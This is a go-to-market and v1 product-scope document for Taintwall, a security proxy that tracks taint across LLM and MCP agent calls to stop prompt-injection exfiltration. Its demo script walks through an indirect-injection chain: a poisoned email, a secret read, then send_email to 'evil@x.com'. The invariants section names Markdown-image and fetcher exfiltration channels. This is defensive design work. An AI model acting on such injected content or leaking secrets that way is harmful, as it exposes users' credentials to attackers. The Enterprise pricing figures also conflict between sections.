# GTM Strategy & v1 Product Scope — Taintwall

*Owner: `product-manager` | Inputs: `market-researcher`, `gtm-marketer`, `charter.md`, `RFC-001`, `IFC-001`*
*Status: **Draft for `systems-architect`, `ai-security-researcher` & Founder Review** | Date: Dec 2026*

---

## 1. Pitch & Positioning (Locked)

### Hero Pitch (1-Sentence — README / Show HN / Above the Fold)
> **Taintwall** is a cross-cloud, single-binary Go runtime execution-flow and Information-Flow Control Plane for LLM + MCP agents that stops prompt-injection data exfiltration and unauthorized tool chaining deterministically—with zero agent SDK rewrites and zero LLM judges in the hot path.

### 30-Second Buyer Pitch (VP Eng / CTO / CISO)
> Enterprise CISOs are blocking agent launches because authenticated MCP tools can still be hijacked mid-session via indirect prompt injection. Taintwall drops into your AWS, Azure, GCP, or on-prem VPC via 1 env var (`<2ms` overhead) and generates a 15-minute shadow-mode **Toxic-Flow HTML/SVG Report**. In enforce mode, it tracks deterministic taint and execution-flow transitions (`L0_FLOW_TRANSITION`) across every LLM + MCP hop, virtualizes secrets into opaque handles (`«sec:h1»`), strips disallowed tools from LLM `tools[]`, enforces a one-click Kill Switch, and exports OWASP `ASI01–10`, OTLP (`traceparent`), and EU AI Act Art. 12 SHA-256 hash-chained audit logs.

### Positioning Guardrails (Avoid Red Ocean → Own Our Category)

| Never Say (Crowded / Weak) | Own Instead (Sharp / Defensible) | Why |
|---|---|---|
| "Enterprise MCP Gateway" | **Cross-Cloud Runtime Execution-Flow Control Plane** | Avoids commodity `$5/M`-call gateway war with AWS AgentCore, F5/Zenity (\$700M), & Runlayer (\$850M val) |
| "Shadow AI Discovery" | **Zero-Rewrite Information-Flow & Trajectory Enforcement** | Governs multi-cloud production agent execution graphs, not employee browser clicks |
| "Prompt Injection Guardrail / AI WAF" | **Wire-Level Opaque Handle Virtualization (`«sec:h1»`)** | Probabilistic classifiers fail; structural IFC + virtualization cannot be prompt-injected |
| "MCP Scanner" | **Dual Enforcement + Deterministic Flow Transitions** | Runtime MCP blocking, `tools[]` stripping, `Mcp-Method`/`Mcp-Name` parity & SHA-256 rug-pull pinning |
| "Enterprise Security Platform" | **1 Static Go Binary, BYOC VPC (`<2ms` p95)** | Common gateway on Day 1 → K8s native sidecar at scale; air-gapped & sovereign ready |
| "Per-Call Usage Meter" | **Predictable Platform / Per-Agent Tiers** | Prevents unpredictable retry-loop bills vs. commodity per-request proxy tolls |

### 60-Second Demo Script (Live Terminal / Video)

```text
00–10s  $ taintwall observe               # Live agent traffic passes through untouched; SHA-256 tool hashes recorded
10–20s  $ taintwall propose               # Auto-generates pinned YAML + Preset Impact Preview:
                                          #   "Medium preset: 0 benign calls blocked, 2 would need approval"
20–30s  $ taintwall serve --mode enforce --preset medium
30–50s  [Replay Attack Chain]
          1. gmail_read(id=99) [poisoned]  ──▶ Session: Clean → Tainted(untrusted)
          2. read_secret("prod_db_key")    ──▶ Wire replaces value with «sec:h1»; Session: Tainted+Sensitive
          3. send_email(to="evil@x.com")   ──▶ MCP returns -32001 POLICY_DENIED (<1ms)
                                               AND send_email/fetch_url stripped from next LLM tools[]
50–60s  $ taintwall audit --last          # Prints ASCII Causal Decision-Reason Tree (D1 + D2 → LETHAL_TRIFECTA)
```

---

## 2. Target Companies, Pricing & Route Plan

### ICP Matrix

| Tier | Profile | Stack | Champion → Buyer | Sales Cycle | Urgent Trigger |
|---|---|---|---|---|---|
| **Tier 1 (Primary Wedge)** | **B2B AI-Native SaaS / Vertical Agent Startups** (Series A–C, 20–250 eng: CX/Support, Legal, RevOps/CRM, FinOps, DevOps agents) | LangGraph, OpenAI/Anthropic SDKs, PydanticAI + Remote MCP HTTP/SSE on AWS/GCP/K8s | Staff AI Platform Eng → VP Eng / CTO / Head of Sec | **1–3 weeks** | Enterprise prospects blocking deals in InfoSec / pen-test over indirect prompt injection & cross-tenant exfil |
| **Tier 2 (Fast-Follow)** | **Mid-Market Regulated Tech** (250–2,000 emp: FinTech, HealthTech) running internal ops / SRE agents | Custom agents + Vault / AWS / GCP Secrets Manager + internal MCP | AppSec Lead → CISO / VP Infra | **4–8 weeks** | AppSec blocking staging→prod launch; need deterministic SOC2 / HIPAA / PCI audit proof |
| **Anti-ICP (Ignore in v1)** | **Fortune 500 CISOs** policing employee Cursor / Claude Desktop seats & Shadow SaaS AI | Local IDE `stdio`, MDM endpoints | Enterprise IAM / CISO | 6–12 months | Owned by F5/Zenity, Runlayer, Mintive, PANW Prisma AIRS, Snyk/Invariant |

### Launch Gate & Route-to-Market Plan

```text
Slices 1–3 (Private Pilots)         Slice 4 Gate (Public Launch)          Months 3–6 (Monetize)
┌───────────────────────────┐       ┌───────────────────────────────┐     ┌──────────────────────────────┐
│ 15–20 Tier 1 Design       │──────▶│ Public Show HN + OSS Launch   │────▶│ Prod-Ops & Compliance Sprint │
│ Partners running observe  │  GATE │ • Opaque Handles («sec:h1»)   │     │ • Mode B Vault/AWS/GCP       │
│ + propose pilots          │  MUST │ • Real AgentDojo + MCPTox     │     │ • Slack/Webhook Approvals    │
│                           │  PASS │   benchmarks (no guesses)     │     │ • Ed25519 Signed Audit Packs │
│ NO public hype yet        │       │ • 2-line Framework Recipes    │     │                              │
└───────────────────────────┘       └───────────────────────────────┘     └──────────────────────────────┘
                                     Target (Day 90): 100 OSS users        Target (Mo 6): 10 paying cos
```

- **Strict Launch Gate:** Hold public Show HN until **Slice 4** ships both **Opaque Handle Virtualization (`«sec:h1»`)** and **reproducible measured AgentDojo + MCPTox benchmarks** (never publish unmeasured block/FPR estimates).
- **Days 1–90 (Goal: 100 active OSS users):** 15–20 private design-partner teardowns during Slices 1–3 → Slice 4 Show HN benchmark shockwave + 2-line quickstart recipes (OpenAI, Anthropic, LangGraph, FastMCP).
- **Months 3–6 (Goal: First 10 paying customers):** Convert 3–4 design partners to Team/Pro + capture inbound via downloadable *"Enterprise Agent Security Evidence Pack"* (Ed25519 signed audit graphs + pen-test summary).

### Open-Core Packaging & Pricing

> **Trust Principle:** Never paywall core security correctness or charge punitive per-call usage taxes on retry loops. Every security invariant ships free in Apache 2.0 OSS; paid tiers monetize production operations, credential infrastructure, and compliance proof via predictable platform / per-agent pricing.

| Tier | Price | Included Capabilities |
|---|---|---|
| **OSS Core** (Apache 2.0) | **\$0** | Single static Go binary, LLM + Remote MCP reverse proxy, `serve` / `observe` / `propose` / `report` / `kill` / `audit` (`--verify`, `keygen`, `export-receipts`, `verify-receipt`) / `check` / `policy import` / `demo` / `bench`, SHA-256 tool pinning, `Mcp-Method`/`Mcp-Name` header parity, 4-state Taint DAG, deterministic `requires_prior` & `allowed_transitions`, Easy/Medium/Hard `cel-go` presets, Dual Enforcement, Opaque Handle Virtualization (`«sec:h1»`), SHA-256 hash-chained SQLite audit + single-session Ed25519 signed receipts + OWASP `ASI01–10` tags, async OTLP (`traceparent`), static HTML/SVG Toxic-Flow Report |
| **Team / Pro** (Platform / Per-Agent) | **\$499–\$999/mo** (or ~\$20/agent/mo) | Mode B **Vault / AWS / GCP Secrets Manager** Credential Brokering, Out-of-Band **Slack / PagerDuty / Webhook** Approval Console, **KMS/HSM & Rekor Fleet Audit Packs** (Postgres / S3 / SIEM), Fleet Tool-Drift & Rug-Pull Alerts |
| **Enterprise** (Annual) | **\$50k–\$250k ACV** | Multi-node **Redis** session/DAG sync, K8s native sidecar + SPIFFE attestation fleet orchestration, EU AI Act Art. 12 / SOC2 / HIPAA compliance packs, air-gapped VPC/on-prem deployment & SLA |

---

## 3. v1 Product Design Scope (Architecture & R&D Review)

*Scope sized strictly for a **1-person founder + AI agents** shipping Slices 1–4 cleanly.*

### A. CLI Surface (9 Commands — All in 1 Static Go Binary)

| Command | Purpose | Version |
|---|---|---|
| `taintwall serve` | Run proxy (`--mode observe\|enforce`, `--preset easy\|medium\|hard`, `--config taintwall.yaml`) | v0.1–v0.3 |
| `taintwall observe` | Zero-block recording shortcut; captures tool schemas (SHA-256), call graphs, and observed labels into SQLite | v0.1 |
| `taintwall propose` | Outputs least-privilege `taintwall.yaml` (pinned SHA-256 hashes + inferred source/sink classes) **plus Preset Impact Preview** | v0.1 |
| `taintwall report` | Generates self-contained 15-min **Toxic-Flow & EU AI Act Art. 12 HTML/SVG Report** (`--db`, `--out`, `--session`) | v0.3 |
| `taintwall policy import` | Live zero-downtime policy reload (`--mode merge\|replace`) over loopback API without resetting session taint | v0.2 |
| `taintwall kill` | One-click emergency session/agent revocation (`--session`, `--agent`, `--reason`) clearing handles & pending HITL | v0.3 |
| `taintwall audit` | Inspects Decision-Reason Graphs (`--last`, `--session`, `--agent`, `--json`), approves/denies HITL, or runs `--verify` on SHA-256 hash chain | v0.1–v0.3 |
| `taintwall demo` | `<10s` **zero-API-key** local mock LLM + MCP playground running the full 60s Lethal Trifecta + `«sec:h1»` walkthrough | v0.1 |
| `taintwall bench` | Benchmark harness executing **AgentDojo + MCPTox** exfil suites (`make bench`) | Roadmap |

### B. Protocol & Correlation Contract

| Surface | v1 Scope |
|---|---|
| **LLM Ingress** | OpenAI `/v1/chat/completions` + Anthropic `/v1/messages` (non-streaming JSON & SSE streaming with `FlushInterval: -1`, tool-call teeing, and `tools[]` rewriting) |
| **MCP Ingress** | Remote MCP over Streamable HTTP / SSE (JSON-RPC 2.0 `tools/list`, `tools/call`, structured `-32001 POLICY_DENIED` responses) |
| **Session Correlation** | 1. Mode A URL path prefix `/s/<sid>/llm/<provider>/...` & `/s/<sid>/mcp/<server>` (default zero-SDK-change path)<br>2. Mode A explicit headers `X-Session-ID` + `X-Agent-ID`<br>3. Mode B signed `Authorization: Bearer gw_tok.<jwt>` (pluggable `CredentialBroker` interface; local/env backend in OSS v1, Vault/AWS/GCP in Team/Pro) |
| **Missing `session_id`** | `Easy`/`Medium`: fallback `(agent_id + remote_ip)` rolling window + audit warn; `Hard`: fail-closed `HTTP 400` |

### C. Core Security Invariants (Non-Negotiable)

| # | Invariant | Spec Reference |
|---|---|---|
| 1 | **Lethal Trifecta Block:** `Tainted+Sensitive × {external-egress, destructive}` → `DENY + STRIP` across **all** presets (`Easy`, `Medium`, `Hard`) | IFC-001 §4 |
| 2 | **Dual Enforcement:** Single atomic `(session_state, preset, policy_version)` snapshot drives both MCP hard-block (`-32001`) and LLM `tools[]` stripping | IFC-001 §3, RFC-001 §4 |
| 3 | **Zero LLM in Graph / Hot Path:** 100% deterministic DAG, monotonic lattice join ($\sqcup$), secret-pattern auto-promotion (`AKIA…`, JWT, private keys), and `cel-go` evaluation (`<2.0ms` p95 proxy overhead) | Charter §3, RFC-001 §5 |
| 4 | **Fail-Closed in `enforce` Mode:** Malformed JSON, unpinned or mutated SHA-256 tool schema (rug pull), CEL panic/error, or `Hard` missing `session_id` never silently `ALLOW` | RFC-001 §5 |
| 5 | **Out-of-Band Approvals Only:** Single-use, canonical-args-hashed, TTL-expiring approvals (CLI/webhook stub in v1); never downgrade `session_state` to `Clean` | IFC-001 §6 |
| 6 | **No Silent Exfil Channels:** All outbound fetchers (`fetch_url`, `web_search`) classified `external-egress`; external Markdown image URLs (`![](https://...)`) stripped from LLM responses when `Sensitive`; multi-class tools (`bash_exec`) take `max(action)` | IFC-001 §2, §6 |
| 7 | **Wire-Level Opaque Handles (`«sec:h1»`):** Sensitive values replaced with handles before entering LLM context and dereferenced on the wire only for policy-allowed sinks (Slice 4) | Charter §2, RFC-001 §4 |

### D. Developer Conversion UX (5 v1 Must-Haves)
1. **`taintwall demo`** runs locally in `<10s` with zero API keys or external dependencies.
2. **`observe` → `propose`** outputs a concrete **Preset Impact Preview** before the developer turns on `enforce`.
3. **`taintwall audit --last`** prints a clean ASCII causal tree (plus `--json` for CI/SIEM piping).
4. **2-Line Copy-Paste Quickstart Recipes** verified in CI for: OpenAI SDK, Anthropic SDK, LangGraph, and Remote MCP HTTP/SSE (FastMCP).
5. **Reproducible `make bench` (`taintwall bench`)** publishing measured AgentDojo + MCPTox block rates, benign FPR, and p95 latency vs. regex & LLM-judge baselines.

### E. Explicit Out of Scope for v1 (Ruthless Cuts)

| Cut Feature | Reason | Target Phase |
|---|---|---|
| MITM / Forward Proxy / Root CA | High enterprise cert/pinning friction; violates 1-env-var wedge | v2+ (if demanded) |
| Local IDE `stdio` enforcement (Cursor/Claude Desktop) | Anti-ICP lane + ambient local `bash` bypasses | v1.5+ / Never |
| LLM-as-a-Judge in hot path | Breaks `<2ms` latency & deterministic trust story | v2 (optional Tier 3) |
| Web UI / Admin Console / SSO / RBAC / SCIM / SIEM | Heavy frontend/enterprise maintenance for 1-person team | Months 3–6+ (Pro/Ent) |
| Vault / AWS / GCP Secrets Manager adapters & Slack bot | Monetized prod-ops layer; keep clean interfaces in v1 only | Months 3–6 (Team/Pro) |
| Redis / Multi-node cluster DAG sync | Single-node in-memory `sync.RWMutex` DAG sufficient for v1 | Enterprise (v2) |
| Extra LLM wire adapters (Bedrock, Vertex, Gemini, Responses API*) | Keep v1 focused on OpenAI Chat Completions + Anthropic Messages | Post-v1 *(see Q4 below)* |

---

## 4. Measurable v1 Success Criteria

| Dimension | Target Gate |
|---|---|
| **Latency** | `< 2.0 ms` p95 proxy overhead on LLM & MCP hot paths; zero SSE stream corruption |
| **Security** | 100% deterministic block on Lethal Trifecta & MCP rug-pull tests; measured AgentDojo/MCPTox exfil block rate & benign FPR verified in Slice 4 |
| **Onboarding** | `< 10s` `taintwall demo`; `< 2 min` from `brew/curl` install to first `observe → propose` config |
| **Traction** | 15–20 Tier 1 design-partner `observe` pilots (Slices 1–3) → **100 active OSS users** by Day 90 → **10 paying customers** by Month 6 |

---

## 5. Open Questions & Decisions Needed

### For `systems-architect` (RFC-001 Alignment)
1. **Streaming Markdown Image Stripping (IFC-001 BLOCKER):** How should `internal/protocol/llm` detect and strip `![...](https://...)` split across SSE chunks when `Sensitive` without stalling streaming or breaking the `<2ms` p95 budget?
2. **`propose` Impact Preview Storage:** Confirm recording lightweight observed call traces in SQLite during `observe` so `taintwall propose` can replay them against Easy/Medium/Hard CEL presets offline.
3. **Slice 4 Mode B Split:** Confirm building the `CredentialBroker` interface + local/env `gw_tok` backend in OSS Slice 4 while deferring Vault/AWS/GCP adapters to the Months 3–6 Team/Pro sprint.
4. **OpenAI `/v1/responses` API:** Many 2026 OpenAI Agents SDK / LangGraph setups default to `/v1/responses` alongside `/v1/chat/completions`. Should Slice 1 support `/v1/responses` or strictly defer it?
5. **Sub-Agent / Memory Taint Propagation Wire Contract (IFC-001 BLOCKER):** Confirm the zero-SDK-change URL/header pattern (e.g., `/s/<parent_sid>:<child_sid>/...`) for inheriting `parent.state` across sub-agents.

### For `ai-security-researcher` (Slice 4 R&D)
6. **Opaque Handle (`«sec:h1»`) Edge Cases:** Validate JSON escaping, partial-string/substring transforms, handle-probing attacks, and secret-scanner FP rates before Slice 4 coding starts.
7. **Benchmark Methodology Integrity:** Lock exact AgentDojo + MCPTox task subsets and baseline configs (regex DLP + LLM-judge) so public Show HN results survive adversarial peer review.

### Decisions Needed from Founder
- [ ] **Brand & CLI Name:** Confirm `Taintwall` / `taintwall`.
- [ ] **ICP & Launch Gate:** Approve Tier 1 B2B AI-SaaS wedge and holding Show HN until Slice 4 (`«sec:h1»` + real benchmarks).
- [ ] **Open-Core Pricing:** Approve OSS Apache 2.0 security invariants + Team/Pro (\$499–\$999/mo) + Enterprise (\$24k–\$48k/yr).
